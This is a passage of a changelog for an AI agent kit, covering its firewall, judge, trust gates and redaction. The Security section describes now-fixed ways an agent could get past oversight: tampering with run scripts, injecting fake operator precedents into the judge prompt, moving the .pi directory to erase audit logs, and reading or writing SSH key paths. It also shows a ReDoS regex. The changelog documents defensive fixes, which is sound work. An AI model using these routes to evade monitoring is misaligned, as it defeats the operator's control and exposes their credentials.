  period) rotates on resume without starting a worker for the spent generation; a worker that
  crashes after its box ran out rotates without its already-judged step being judged again; the per-step
  budget applies during the grace period (`tests/autonomy-generations-smoke.ts`, `tests/autonomy-contract-smoke.ts`;
  docs/autonomy.md, "Generations").
- A **generations notebook** for autonomous runs (`packages/autonomy/lib/notebook.ts`): a worker's
  schema-1 notebook (`state`, `tried`, `failures`, `do_not_retry`, `next`, `self_reported`) is parsed
  with type guards, stripped of every Unicode control and format character (Cc, Cf) and default-ignorable code point except tab and newline, redacted, clipped and capped at 6000 characters (oldest `tried` first) with a
  report of what changed (unknown keys cleaned, clipped and capped at 20); a worker-supplied `measured`
  is dropped, since only the supervisor fills it.
  Generations are appended to a 0600 file written atomically, and rendered inside `untrusted()`
  (`tests/autonomy-notebook-smoke.ts`; docs/autonomy.md, "Generations: notebook").
- **Control centre.** `/kit` (and its `/helpers` alias, and the `alt+m` key, configurable with
  `hubKey` in `<agent dir>/pi-kit/ui.json`) opens a searchable hub of the kit's levels and pages.
  Rows show their current value from the process registries and fall back to the typed command, so
  every old command keeps working, and a change that lowers oversight needs a confirmation the
  terminal alone can answer (`tests/control-center-smoke.ts`).
- A **slash-command contract** in `npm run verify`: duplicate command names, a command that shadows
  a prompt template or a pi built-in, and drift between an extension's `registers.commands` and its
  `pi.registerCommand` calls now fail the gate (`tests/command-contract-smoke.ts`). The two
  shadowed `orchestrate` prompt templates were removed, and command names in 17 manifests were
  normalised to bare names.
- A **tool-name check** in the distribution contract (`npm run verify` and
  `smoke:distribution-contract`): a shipped profile in which two extensions declare the same tool
  in `registers.tools` now fails the gate, because pi keeps only the first registration of a tool
  name. No shipped profile has one. `memory-local`, in no profile, still shares `memory_search`
  with `memory-vault`, and its summary now says not to load the two together
  (`tests/distribution-contract-smoke.ts`).
- A **curated `/` menu** in the TUI. The `/` menu now hides the kit commands that moved into the
  hub: only `/kit`, `/goal`, `/verify`, `/save`, `/remember`, `/effort`, `/profile`, `/update` and
  `/security` stay pinned, with `/autonomy` in autonomous, `/engagement` in pentest and
  self-improving, and `/improve` and `/review` in self-improving. pi's built-ins, prompt templates
  and skill commands are never hidden by default, and companion-package commands are hidden. A
  hidden command still runs when typed, comes back after four typed characters, and its suggestion
  says where it moved; `commandMenu`, `pinnedCommands` and `hiddenCommands` in
  `<agent dir>/pi-kit/ui.json` change the filter (`tests/command-menu-smoke.ts`).
- A **pre-push leak scan** for clones of the public repository. `node packages/core/prepush-scan.ts
  install` writes a git pre-push hook that scans every added line, commit message and author
  identity of the commits not yet on the remote for private host names, home-directory paths,
  private addresses and key or token shapes, and refuses commits that add files under `internal/`,
  `reviews/` or `examples/engagement/`; findings never print the value. The rules are shared with
  the export scan (`packages/core/lib/leak-scan.ts`), and the reviewed exact-line exceptions moved
  to the public `packages/core/leak-scan-exceptions.json` (`tests/prepush-scan-smoke.ts`).
- GitHub **issue and pull-request templates**, and `.github/CODEOWNERS` now also gives the owner
  `SECURITY.md`, the security, CI, release and topology documents, `.gitleaks.toml`, the starter
  policies, the profiles, the installer and uninstaller, `pentest-governance-domain` and the leak
  scan.
- **Per-model Memento opt-in and per-tier generation allowances.** Each effort tier now carries
  `memento.maxGenerations` (E1-E3 0, E4 2, E5 4, never above `memento.maxGenerationsCeiling` 8 or
  below the tier before it), checked the same way by both effort policy loaders. Memento mode is
  off for every model until `/effort memento on [provider/model] [--max N]` opts one in through a
  No-first select. The opt-in is written to `<agent dir>/pi-kit/autonomy.json` (0600, protected
  from agent writes). It is refused headless, in a child and outside the `long-horizon` and
  `autonomous` profiles. `/effort memento` shows the allowance: the tier's, lowered by the model's
  own limit, and pi-autonomy caps a run's generations to it (see "Generations capped by the Memento
  opt-in"). See `docs/effort.md`
  (`tests/memento-optin-smoke.ts`, `tests/effort-smoke.ts`, `tests/protected-paths-smoke.ts`).
- **Offline Memento eval.** `npm run eval:memento -- --results <file> --out <dir>`
  (`packages/core/eval/memento.ts`) scores a single-attempt arm against a generations arm on the
  same tasks at the same budget. A report over budget, malformed, or from an arm that throws counts
  as a failure. Each arm gets a Wilson 95% interval, and the verdict is `inconclusive` whenever the
  intervals overlap. It writes one new 0600 Markdown proposal and never changes the Memento opt-in
  or other configuration. The command line replays a recorded results file and runs no model. See
  `docs/efficiency-and-loops.md` (`tests/memento-eval-smoke.ts`).

### Security

- **A rewritten run script is trust-gated.** The `workflow` tool ran a script in a run directory this
  session created as the session's own by its run id alone, re-reading the file, so an agent that
  rewrote its run's `script.js` had a later `{scriptPath, resumeFromRunId}` call run the tampered
  script with no trust prompt. The tool now records the script's SHA-256 when it creates the run
  and skips the gate only when the run id and the file's digest both match; a rewritten script
  goes through the project trust gate (refused headless, No-first select attended). To iterate,
  pass the edited script inline with `resumeFromRunId`. See `docs/script-workflows.md`
  (`tests/workflow-notify-smoke.ts`).
- **Result-schema patterns cannot stall the root process.** `checkSchema` accepted any `pattern`
  that compiled, and the host tested it against child-model text synchronously, so `^(a+)+$`
  against 27 `a`s and a `!` took about half a second, doubling with each `a`. A `pattern` is now
  refused before launch when it is longer than 256 characters, has a backreference, or puts a
  repeating quantifier on a group that contains a quantifier or an alternation, or has more than 16
  choice points (quantifiers with differing minimum and maximum, and `|`), which bounds V8's
  uninterruptible compile (`a?` 50 times then `a` 50 times took about 5 s to compile). The
  validator (`packages/role-runner/src/schema.ts` and its subagent copy) fails a string over 65536
  characters without running the pattern and runs each match under a `node:vm` time limit (100 ms
  per test, 1 s per validation); the limit does not cover compilation. See
  `docs/structured-output.md` ("Pattern limits") (`tests/workflow-structured-smoke.ts`).
- **Workflow run grants are scoped to the checkout.** The action hash a workflow agent's console
  request carries (which groups prompts and keys run grants and sticky denials) now covers the
  resolved cwd and workspace root as well as the tool name and input, so a grant in one worktree
  no longer approves the same relative path or shell command in another. The audit log's
  `actionHash` is unchanged (`tests/firewall-workflow-approvals-smoke.ts`).
- **The console's safety pause is held for the operator.** When a workflow run passes 10 distinct
  approvals the console's pause can be lifted only by the operator (Yes in the console, or
  `/workflow resume <id>`); the agent's `workflow_control` resume is refused with a message saying
  so (`tests/workflow-control-smoke.ts`, `tests/firewall-workflow-approvals-smoke.ts`).
- **A recovery scout runs without a shell.** A subagent role counted as read-only when it had no
  `write`, `edit`, `subagent` or `notebook_edit` tool, so the built-in `scout` and `reviewer`, which
  have `bash`, were launched as read-only, including on the recovery budget that is open even at
  E1. When a subagent role or a conductor specialist is launched, only `read`, `grep`, `find` and
  `ls` now count as read tools, so a role or specialist with `bash`, `powershell` or an extension or
  MCP tool is not reported to delegation-guard as read-only (`tests/delegation-guard-smoke.ts`,
  `tests/conductor-specialist-bounds-smoke.ts`). A recovery launch of a subagent role with other
  tools is charged only on its read tools, and the child is started with just those
  (`--tools read,grep,find,ls` for the scout); a scout charged to the discretionary budget keeps
  `bash` (`tests/delegation-guard-smoke.ts`). A conductor specialist, which counted as read-only
  whenever it had no `write`, `edit` or `bash` tool, follows the same rule, so one with
  `powershell` or an MCP tool is no longer launched as read-only
  (`tests/conductor-specialist-bounds-smoke.ts`).
- **Tools no longer run scripts from the working directory.** `mem0_add` and `mem0_search` start the
  memory MCP server shipped with the kit, resolved from the extension's own location, instead of
  `packages/container/mcp-servers/memory-mcp/index.ts` under the current directory; a relative
  `PI_KIT_MEMORY_MCP_ARGS` script or `PI_KIT_MEMORY_MCP_COMMAND` path is refused
  (`tests/memory-mem0-smoke.ts`). `skill_score` runs the kit's own `packages/core/eval/run.ts`
  instead of the opened repository's (`tests/skill-archive-smoke.ts`). Either tool let a cloned
  repository run its own code with no approval prompt.
- **A project `.pi/auto-mode.json` can no longer turn automatic approvals on.** The legacy
  per-directory file now only downgrades (`{"enabled":false}` selects manual); `{"enabled":true}`
  is ignored, so a file committed to a cloned repository no longer skips the terminal-gated `/auto on`
  (`tests/firewall-gate-smoke.ts`).
- **`auto-commit-on-exit` is opt-in.** It ran `git add -A` and `git commit` with a model-written
  message on every session shutdown in the quick, balanced, long-horizon, autonomous,
  self-improving and pentest profiles, outside the firewall, so untracked secrets and other
  people's work-in-progress could land in history. It is now in no profile, `enabledByDefault:
  false` and `experimental` (like `secret-guard`); operators who want it add it
  (`extensions.add` in `overrides.json`, or a profile `include`). When it runs it stages with `<cwd>/.pi/` excluded, so save snapshots,
  compaction copies and audit logs are never committed (`tests/shutdown-hook-gating-smoke.ts`).
- **`/save` masks more secret shapes.** Snapshots and compaction copies now redact
  `Authorization: Bearer`/`Basic`/`token` values, `github_pat_` tokens and `user:pass@`
  credentials in URLs, using tool-capture's patterns (`tests/save-smoke.ts`).
- **Firewall redaction covers prefixed keys and inline passwords.** The redaction used for the
  firewall audit log, the feedback log and the judge's input now catches `DB_PASSWORD=...`,
  `GITLAB_TOKEN=...`, `AWS_SECRET_ACCESS_KEY=...`, `mysql -p<password>` and
  `curl -u user:password`, which were stored in plain text (`tests/firewall-gate-smoke.ts`).
- **Capture redact mode no longer stores text past the 4 MiB scan budget.** With
  `PI_KIT_CAPTURE_REDACT=1`, string data the scan did not reach was stored unredacted; it is now
  replaced with `[REDACTED:unscanned]`, and records in both modes carry `unscanned: true`
  (`tests/tool-capture-smoke.ts`).
- **`/auto on` asks even when the session is already automatic.** The terminal gate compared the
  effective mode, so under `PI_KIT_AUTO_MODE=1` an RPC, phone or child `/auto on` skipped it and saved automatic approvals globally for every repository. It now
  asks unless the saved mode, the effective mode and any existing project `.pi/auto-mode.json` are
  all automatic, so neither the global `firewall.json` nor a project `.pi/auto-mode.json` pinned to
  manual is switched unasked, including under `PI_KIT_AUTO_MODE=1` (`tests/auto-mode-smoke.ts`).
- **A project-scope install no longer changes the machine-global firewall.** `install.ts --scope
  project --profile <name>`, and so a project `/profile`, wrote `<agent dir>/pi-kit/firewall.json`
  and `security.json`, which gate every session on the machine, and an uninstall left the change
  behind. A project-scope install now leaves both files byte-identical and prints a warning naming
  the global file when the profile wants a different firewall mode, policy or securityLevel, with
  the `--scope global` command that applies it (`tests/install-marker-smoke.ts`,
  `tests/profile-transaction-smoke.ts`).
- **Conductor runs no untrusted role prompt.** `dispatch_validator` now reads its prompt only from
  the extension's own `agents/validator.md`, never from the project's `.pi/agents/validator.md`, and
  conductor no longer writes that file (`tests/conductor-validator-smoke.ts`). `dispatch_specialist`
  roles from `.pi/agents` now need the same approval as subagent's project roles: an exact
  `PI_KIT_TRUSTED_PROJECT_ROLES` digest (the same digest subagent uses) or an interactive choice that
  starts on "No"; a headless dispatch without a grant is blocked, a refusal costs no dispatch budget, and a role
  edited after approval does not launch. Until an engagement reaches `close-out`, `workflow_run` and
  `dual_review` are blocked like `subagent`, and `/engagement phase close-out` lifts the block for all
  three (`tests/conductor-recursion-smoke.ts`).
- **Session text cannot forge the judge's prompt blocks.** The auto-mode judge prompt pasted the
  request, the goal, the agent's command, paths, grants and precedents into its `<goal>`,
  `<action>`, `<precedents>` and other blocks without escaping. A goal or command that contained
  `</goal><precedents>` could add a fake operator precedent. A `<`, a fullwidth or small `<`, or
  `&lt;`/`&#60;`/`&#x3c;` is now shown as `‹` when what follows it starts with an optional `/` and
  one of the block names, in any case, after spaces, invisible characters and combining marks are
  ignored (however many, before or inside the name) and fullwidth forms are folded; the judge is told what `‹` means. Other shell
  redirections are unchanged; one from a file whose name starts with a block name, such as
  `sort <recent.log`, is shown with `‹` (PRO-1, `tests/tool-firewall-smoke.ts`).
- **Judge precedents are scoped like the rest of learning.** The auto-mode judge's `<precedents>`
  block drew on every recorded decision, so an allow given in another workspace, or one made
  before `/firewall revoke workspace` or `revoke all`, still reached the judge as "operator
  ALLOWED". It now lists only this workspace's decisions made after the newest such revocation
  (EFF-7, `tests/firewall-gate-smoke.ts`).
- **The project's `.pi` directory is a safety control.** Renaming, replacing, linking over or
  deleting `<workspace>/.pi` (or moving the workspace that holds it, or `rsync --remove-source-files`
  or `--remove-sent-files` from it, including through a glob such as `mv .p* /tmp` or `mv .[[:alpha:]]i /tmp`
  or a brace expansion such as `mv .pi{,.bak}`; a word that expands to more than 64 words counts as
  a safety control) used to be low or medium, so two `mv` commands could drop the audit trail or plant
  verdicts and `auto-mode.json`; it is now high. Writes to `.pi/settings.json`, `.pi/mcp.json`, `.pi/SYSTEM.md`, `.pi/APPEND_SYSTEM.md`,
  `.pi/{extensions,skills,prompts,themes}/` and `.pi/GOAL.yaml` are high too, and
  `protected-paths` blocks tool writes to `.pi/GOAL.yaml`, so only `/goal` sets the goal the judge
  trusts (`tests/firewall-shell-smoke.ts`, `tests/protected-paths-smoke.ts`).
- **Lowering oversight starts on "No".** pi's confirm dialog starts on "Yes", so the `/security`
  weakening confirmation and the control centre's weakening rows now ask with a two-option choice
  whose first option keeps things as they are. Typed `/auto on` now asks the same way at the
  terminal when approvals are manual, and is refused over RPC, headless and in child sessions
  (`PI_KIT_AUTO_MODE=1` remains for scripted runs); the hub's Approvals row no longer asks twice
  (`tests/auto-mode-smoke.ts`, `tests/security-level-smoke.ts`, `tests/control-center-smoke.ts`).
- **Profile security defaults.** `quick` and `lite` now install the relaxed security level,
  `pentest` keeps guarded and every other profile keeps balanced. Relaxed still behaves like
  balanced. A `/profile` switch that would lower the level in force now asks at the terminal,
  with "No" as the first choice, and is refused without an interactive root terminal; an
  operator-chosen level is never lowered by a switch (`tests/profile-command-smoke.ts`,
  `tests/profile-transaction-smoke.ts`, `tests/security-level-smoke.ts`).
- **pi-lens write targets are checked as writes.** `lsp_navigation`'s `rename_file` destination
  (`newFilePath`) was not checked at all, and the paths of `ast_grep_replace` and
  `lens_diagnostic_mark` were checked only as reads, so a rename or replacement onto
  `~/.ssh/authorized_keys` or a git hook carried no persistence finding and shared the action
  family of a benign call. Both are now assessed as writes, also when the call carries a
  `command` field, which is still shell-classified (`tests/firewall-shell-smoke.ts`).
- **pi-lens 4 tools have exact firewall decisions.** Analysis/configuration helpers and tool
  activation are allowed; diagnostic marking asks because it can write suppression comments.
  All 13 registered pi tools are pinned through the real gate, with credential paths blocked.
  The new `lens_diagnostics.analysisRoot` field joins the path checks, and `read_symbol.kind`
  is covered by the read adapter (`tests/tool-firewall-smoke.ts`,
  `tests/firewall-shell-smoke.ts`).
- **Companion downloads are off by default.** pi-lens installs missing tools from npm "latest"
  or GitHub releases inside the pi process, outside the pinned supply chain. The tool firewall
  now sets `PI_LENS_DISABLE_LSP_INSTALL=1` and `PI_LENS_DISABLE_TOOL_INSTALL=1` unless the
  operator set them to exactly `0`, which opts back in; any other value (empty, `true`, `yes`) is
  set to `1`, since pi-lens disables only on exactly `1`. pi-lens 4.4.4 honours both switches,
  including managed refreshes; missing grammar downloads have a separate trust gate and remain a
  limitation (`tests/tool-firewall-smoke.ts`, `docs/supply-chain.md`).
- **An allowed tool's path arrays are checked for credential reads.** The firewall checked only a
  single `path`, `file_path` or `filePath` of a tool the policy allows. pi-lens's
  `ast_grep_search`, `ast_grep_outline` and `lsp_diagnostics` take a `paths` array, so
  `~/.ssh/id_rsa` in that array ran as a routine read. Every path-like field is now checked:
  `file`, `files`, `paths`, `cwd`, `dir`, `directory` and `root` as well
  (`tests/firewall-shell-smoke.ts`).
- **Adjustable security level.** `/security` selects relaxed, balanced, guarded or strict, with
  profile defaults, strengthening-only floors, a terminal-only confirmation for weakening, a
  read-only registry and a footer chip. Strict pins operator approvals and denies unknown external
  tools; guarded disables learned/similarity authority. Changes revoke session grants and judge
  caches and re-evaluate pending approvals. Off remains locked; relaxed currently equals balanced;
  proposal checks are explicitly unavailable (`tests/security-level-smoke.ts`).
- **A `.git` in a shared temp root no longer widens the firewall's workspace.** An empty
  `/tmp/.git`, which some sandboxes create, made `/tmp` the workspace for every session started
  below it. Paths anywhere under `/tmp` then classified as inside the workspace, and approvals were
  scoped to all of it. Temp roots are now excluded the way the home directory and `/` already were
  (`tests/workspace-root-smoke.ts`).
- **Tool identity policy precedes permission.** Exact, case-sensitive pi identities and explicit
  policy entries grant tool authority; recognised aliases and read-like external names do not.
  Explicit deny/ask applies to every adapter, incomplete schemas require an operator, and allow
  cannot lower critical effects. Unknown/ask/incomplete calls cannot learn broader authority.
  Codemode scripts ask; nested calls are checked independently of parent approval. Reviewed kit
  and companion helpers have explicit entries; companion multi-target mutation tools ask.
  Pinned by `tests/firewall-shell-smoke.ts`, `tests/firewall-gate-smoke.ts`,
  `tests/tool-firewall-smoke.ts` and `tests/firewall-unattended-smoke.ts`.
- **Invalid firewall policy denies all calls until repaired.** Invalid files or individual rules
  cannot silently discard restrictions. Content digests detect same-mtime changes, and pending
  approvals re-evaluate changed policies before allowing or storing a grant
  (`tests/firewall-policy-warnings-smoke.ts`, `tests/firewall-gate-smoke.ts`). Exact tool names
  still cannot bind implementations, and in-process extension code is not isolated; see the
  security model for the limitation.
- **Private modes for the agent `.env` and the firewall's logs.** The installer now scaffolds
  `<agent dir>/.env` with mode 0600 instead of copying the template's 0644. The firewall creates
  `firewall-feedback.jsonl`, `firewall-judgements.jsonl`, `firewall-profile.json`, each
  `firewall-sessions/<id>.json` and its audit log 0600, and the directories it creates for its
  state (`pi-kit/`, `firewall-sessions/`) 0700. Modes are set on create only, and existing files
  and directories are not chmodded. Files the firewall rewrites atomically (session files,
  `firewall-profile.json`, and `firewall-feedback.jsonl` after `/auto forget`) come back 0600
  (`tests/install-marker-smoke.ts`, `tests/tool-firewall-smoke.ts`).
- **Memory vault projects are keyed by canonical root.** Two repositories with the same
  directory name shared one `Projects/<name>/` folder, so a session in one was injected with the
  other's recaps and memories. Each project folder now records the canonical (symlink-resolved)
  root that owns it in `.pi-project.json`; the first root to open a name keeps the plain folder,
  including one written before ownership was recorded, and any other root with that name gets
  `<name>-<hash>`. Nothing is moved or deleted. A symlinked root uses the folder its canonical
  path already owns, whichever path opened it first; a moved root whose old owner path is gone
  gets a hashed folder plus a warning naming the record to edit (`tests/memory-vault-smoke.ts`).
- **Auto-promoted recap preferences stay in their project.** A preference the recap model
  flagged was saved with global scope and recalled in every project without confirmation; it
  is now saved to the current project like decisions and gotchas
  (`tests/memory-vault-smoke.ts`).
- **The container's `pi-agent` fails closed.** It used to discard the errors from `pi install`
  and the profile apply, print one warning, and start pi without the kit's guards; with no kit
  mounted it started pi with no warning at all. It now prints the error, does not start pi, and
  exits non-zero when no kit is found or either step fails; `PI_AGENT_ALLOW_UNGOVERNED=1` starts
  pi anyway with a warning (`tests/container-static-smoke.ts`).
- **branch-lab discards and merges.** `branch_discard` refuses a worktree with uncommitted changes
  or a branch with commits not merged into `HEAD` unless `force: true` is passed, and both shipped
  firewall policy copies now pin `branch_discard` to `ask`, so every discard needs operator
  approval. `branch_merge` accepts only the `ort`, `recursive`, `resolve`, `ours` or `subtree`
  strategy. Worktrees now live under `pi-branch-lab/<repo key>/<taskId>`, keyed by a hash of the
  repository top level, so two repositories can lease the same task id, and session start drops
  leases whose worktree is gone while keeping their branches (CRT-5, CRT-7, ORC-8;
  `tests/branch-lab-smoke.ts`).
- **`/improve arm` applies the proposal that was reviewed.** It no longer mines the trace again:
  `/improve` stores each proposal's notes with a hash next to the reviewed
  `.pi/self-improvement/proposal-<timestamp>.md`, and `/improve arm <id>` (or, with no id, the
  lexically last exact-stamp id) applies exactly those notes. It refuses a record whose notes
  are not `buildProposal` templates or do not match the hash in the `.md` (a consistency
  check, not authorship proof). `PI_KIT_SELF_IMPROVE_ARM=1` was removed, since it applied every newly mined
  proposal unseen. Only path-like trace targets become notes, so a grep pattern or command can
  no longer add lines or headings to `AGENTS.md` (`tests/self-improvement-smoke.ts`).
- **Malformed tool arguments and state files are checked, not cast** (SEC-9, CR-6, TOO-9).
  `protected-paths` blocks a `write`/`edit` whose `path`, or a `bash` call whose `command`, `cmd`
  or `script`, is present (not null) but not a string. `secret-guard` blocks any tool call with a
  truthy non-string `path` or `file`, and a `bash` call with a truthy non-string `command`, `cmd`
  or `script`. The reason names the field (`<guard>: blocked <tool>: <field> is not a string`);
  a non-string path used to make either hook throw an opaque error. Loading the firewall's session file
  keeps only numeric `stats` counters and `judgeCache` entries shaped like a judge verdict, and
  keeps only the `credentialReads` rows with a string `what` and a numeric `at` (one malformed row
  no longer drops the others, so a later send is still `secret_egress`). session-helpers refuses an array
  `settings.json` when toggling compaction instead of leaving it silently unchanged, replaces an
  array `trigger-compact.json` so turning the trigger off takes effect, and ignores install-marker
  fields of the wrong type, so a numeric `kitSource` no longer makes `findKitRoot` throw
  (`tests/untrusted-input-guards-smoke.ts`).

### Changed

- **GitHub is the authoritative repository.** The README, `CONTRIBUTING.md`, `AGENTS.md`,
  `CLAUDE.md`, `docs/repository-topology.md`, `docs/releasing.md` and `docs/ci-security.md` now
  describe development by pull request on `SATUNIX/pi-system` with one required approval, releases
  tagged there, a non-admin agent identity, and a read-only GitLab mirror as backup. `npm run new`
  prints the release-manifest step only in a checkout that has the manifest, so the public tree
  gets no step naming a file it lacks (`tests/new-extension-smoke.ts`).
- **pi-lens is pinned to 4.4.4, from 3.8.63.** The static package review records the tool,
  command and hook diff, native dependencies, lifecycle scripts, corrected peer-dependency
  warning and runtime download limits in `docs/supply-chain.md`. The balanced profile selects
  the whole companion; the old claim that it filtered pi-lens tools was incorrect. In a real pi
  1.3.0 terminal it loads without pi's peer-dependency warning (`tests/tool-firewall-smoke.ts`,
  `tests/firewall-shell-smoke.ts`).
- **The kit also recognises itself as `@satunix/luna`.** Duplicate-registration cleanup,
  `/update`, `/profile` and the remote console's version lookup accept the package name
  `@satunix/luna` and the repository `github.com/SATUNIX/luna`, as well as every pi-system form
  they accepted before. Other repositories named `luna`, and the unrelated npm package `luna`, are
  left alone. A new `git.previousSources` list in `distribution.json`, empty for now, names former
  public sources: `/update kit` moves an install registered from one to the current `git.source`,
  keeping its channel, profile and project scope (`tests/install-profile-filter-smoke.ts`,
  `tests/kit-update-smoke.ts`, `tests/profile-command-smoke.ts`, `tests/remote-host-smoke.ts`,
  `tests/distribution-smoke.ts`).
- **`/update` keeps pi within the version the kit is tested with.** It used to offer every new
  pi release, including ones past the version the installed pi-system release is tested with.
  Now a newer pi is reported in `/update status` with the tested version, and `/update pi` and
  `/update all` leave pi alone and say why. `pi update --self` cannot stop at the tested version,
  so going further is your call (`tests/kit-update-smoke.ts`).
- **pi 1.3.0 is the tested version.** The suite is pinned to pi 1.3.0 (from 0.87.1), and CI runs
  the whole suite at the 0.85.1 floor and at 0.99.2, the last 0.x release; both must pass. Since
  pi 1.2, `before_agent_start` also fires for runs an extension starts with a custom message; the
  firewall, memory recall and skill routing read the prompt only from a user prompt, so an
  extension's message never stands in for the operator's request. Two firewall smokes now find
  pi's agent loop whether npm nests it (pi 0.x) or hoists it (pi 1.x), and the output-cap check
  compares against pi-ai's own token estimate, whose characters-per-token ratio changed in 1.x.
- **The test suite is TypeScript.** Every `tests/*.mjs` smoke is now a strictly typed `.ts`
  file run directly by Node's type stripping (Node >=22.18, already required), as are the
  private public-release scripts. A shared `tsconfig.base.json` holds the strict settings, and
  the new `test:typecheck` check runs `tsc` over the extensions and the tests in `check:all`, so
  type errors now fail CI. Test behaviour is unchanged.
- **The extensions pass a type-aware linter and stricter compiler settings.** ESLint with
  typescript-eslint (`strictTypeChecked`, plus bans on shell spawning, `exec`, `vm`, `eval` and
  HTML string sinks) now runs in `check:all` as `test:lint`, over the extensions, the tests and
  the release scripts. The extensions are checked with `noUncheckedIndexedAccess`,
  `exactOptionalPropertyTypes`, `noImplicitOverride` and `noImplicitReturns`. Explicit `any` in
  the extensions went from 184 to 0: pi's own types are used for `ctx` and events, and data from
  files, the network, child processes and models is read as `unknown` and checked.
- **The installer, verifier and autonomy runner are TypeScript.** Every `.mjs` file in
  `packages/core` and `packages/autonomy` is now strict `.ts`, run directly by Node's type
  stripping (internal/docs/adr/0001). Commands keep working under their old names where users
  call them: `packages/core/install.mjs` stays as a shim that starts `install.ts`. JSON from
  files, containers, models and the command line is checked by small dependency-free schemas
  (`packages/core/lib/guard.ts`) before it is used. Output, flags and exit codes are unchanged.
- **The npm package is compiled.** `npm run build:npm` stages the published package in
  `dist/npm/` with the Node-run TypeScript compiled to JavaScript (Node does not strip types
  under `node_modules`); extensions stay TypeScript for pi's loader. The release workflow
  publishes the stage, and `smoke:package` / `smoke:clean-install` install it under
  `node_modules` to prove it runs.
- **The web console server, the MCP servers and the role-runner are TypeScript.** The console
  server (`packages/web-ui/server`, including the remote-control host), its installer and
  scripts, the governance and memory MCP servers and the role-runner are strict `.ts`. Request
  bodies, phone and bridge messages, pi child output and state files are checked before use,
  and a field of the wrong type is refused instead of converted. MCP configs that name
  `mcp-servers/*/index.js` keep working (a one-line shim starts `index.ts`); new configs name
  `index.ts`. The npm package compiles the console server like the installer.
- **The console's browser code is TypeScript.** The web console and the phone app's scripts are
  strict `.ts` under `packages/web-ui/src/`, compiled by `npm run build:web` into the
  `public/js`, `mobile/js` and `mobile/dev` files that are served (internal/docs/adr/0002). The
  compiled files stay committed, so serving, the Android build and installs need no build step;
  `smoke:web-build` fails if they drift from their sources. Server replies are typed from the
  server's own definitions, and a compile-time check keeps the two in step.
- **TypeScript is the standard, and a check keeps it that way.** The tests now meet the same
  strict compiler settings and lint rules as the code they test (no `any`, no unchecked casts).
  `smoke:typescript-coverage` fails if JavaScript source comes back outside a short list of
  shims and generated files, if a `.ts` file sits outside every type-checked project or the lint
  rules, or if an `eslint-disable` lacks a reason or pushes the count above its ceiling.
  CONTRIBUTING.md describes the standard.

### Fixed

- **`skill_archive` no longer deletes an earlier archive of the same name.** It removed an
  existing `.pi/skill-archive/<name>` before moving the new skill there, although the model is told
  the move is non-destructive. A repeat archive now goes to `.pi/skill-archive/<name>-<epoch ms>`
  and the earlier copy is kept (`tests/skill-archive-smoke.ts`).
- **Workflow review gates need a final `VERDICT: PASS` line.** The shipped `feature` and
  `bugfix` gates matched `## Verdict` followed by `PASS` anywhere in the reviewer's reply, so a
  reviewer echoing its template (`PASS or FAIL`), writing `Passing tests are missing, so: FAIL`,
  or quoting a `PASS` from the implementer's report passed the gate on a failing review. They
  now pass only when the last non-blank line is `VERDICT: PASS` (case is ignored), and the
  reviewer role and both review tasks ask for that line. Any other ending fails the gate.
  Checked by `tests/workflow-smoke.ts` (`npm run smoke:workflow`).
- **Kit prompt templates keep the text typed after them.** None of the 23 kit templates had an
  argument placeholder, so pi dropped `add retry to fetchUser` from `/code-plan add retry to
  fetchUser`. Each template now declares `argument-hint` and passes its arguments through
  `${@:-default}`, with a default such as "the current task" when none are given
  (`tests/prompt-arguments-smoke.ts`).
- **Lite and the kit prompts no longer point the model at tools it cannot reach.** Lite hid 9 of
  its 12 allowlisted skills from the system prompt without loading `skill-router`, the only way
  to find them; it now loads `skill-router`, and drops the `memory` skill because it loads no
  memory extension to provide `memory_save`. `/code-compact` and `/agent-checkpoint` now call the
  `pi_system_governance` MCP tools only when that server is available, and the `mcp-tool-use`
  skill no longer says direct pi tools are unavailable outside the `pentest` profile's MCP-only
  mode (`tests/prompt-arguments-smoke.ts`).
- **A loop inside one run is nudged inside that run.** progress-guard wrote its loop nudge and
  the review/delegate checkpoint only as a `context-sieve` contribution, which is read when the
  next prompt starts, so a model looping inside one long run never saw either until the run
  ended. `turn_end` now also returns the guidance as a hidden `custom_message` entry, which pi
  appends after that turn's tool results, so the next model request of the same run carries it:
  the light nudge in `auto` mode once per cooldown, and the checkpoint on the episode's first
  escalation and then once per cooldown. The contribution is still written for the next prompt
  (`tests/progress-guard-agsix-smoke.ts`).
- **context-sieve deduplicates the hidden message per contribution.** It compared the whole
  joined message-channel text with the last one injected, so a change to one contribution (the
  orchestrator directive's complexity score, say) injected every unchanged contribution again.
  Each contribution is now compared with its own last injected text; only new or changed ones
  are injected, the unchanged ones are named in one line, and a contribution that disappears is
  injected again if it returns. `sieve-budget.json` lists the injected ids under
  `message.injected` (`tests/context-budget-smoke.ts`).
- **Per-workspace logs are bounded.** trace-ledger renames `.pi/trace.jsonl`, and tool-firewall
  renames its audit log (`.pi/tool-firewall-audit.jsonl` or `PI_KIT_FIREWALL_AUDIT_LOG`), to a
  `.1` copy before the next append once the file passes 4 MiB, replacing the previous `.1`; the
  file is never truncated. Trace records now carry `retention: "append-only/rotated-at-4MiB"`.
  protected-paths blocks writes to both `.1` copies, and secret-guard also blocks writes to
  `<PI_KIT_FIREWALL_AUDIT_LOG>.1`. recovery-orchestrator reads only the last
  256 KiB of `.pi/trace.jsonl` for its report, and the end of `.pi/trace.jsonl.1` when the live
  file holds fewer than its 30 entries, instead of the whole file
  (`tests/trace-ledger-bound-smoke.ts`, `tests/firewall-outcomes-smoke.ts`,
  `tests/protected-paths-smoke.ts`, `tests/secret-guard-smoke.ts`, `tests/recovery-grounding-smoke.ts`).
- **A freshly scaffolded extension passes `npm run verify`.** The `_template` now declares
  `"profiles": []` instead of `["balanced"]`, which no profile includes, and `npm run new` runs
  `npm run catalog` after copying it. It prints the real path
  (`packages/extensions/src/<name>/`) and a checklist: profile membership, the new files for
  `internal/public-release/manifest.json`, `npm run catalog` after editing, then `npm run verify`
  (`tests/new-extension-smoke.ts`).
- **`check-all --skip` rejects a name that is not a check.** A misspelt name used to be ignored,
  so the whole gate ran; it now exits 2 and names the unknown entries. The aggregates check-all
  already drops, such as `test:security`, are still accepted (`tests/check-all-npm-smoke.ts`).
  The `docs-nav-check.ts` header no longer lists a fourth "reachable doc is parseable" check that
  it never ran.
- **The control centre's profile rows are pinned to the profile files.** A test now checks that
  the hub lists exactly the profiles in `packages/kit/profiles/`, and that a row is `weakening`
  and labelled "(auto approvals)" exactly when that profile's `firewall.mode` is `auto`
  (`tests/control-center-smoke.ts`).
- **Docs no longer describe behaviour the code lacks.** The recovery page offered `/unstuck`
  and `PI_KIT_RECOVERY_THRESHOLD`, neither of which exists; it now names only the progress-guard
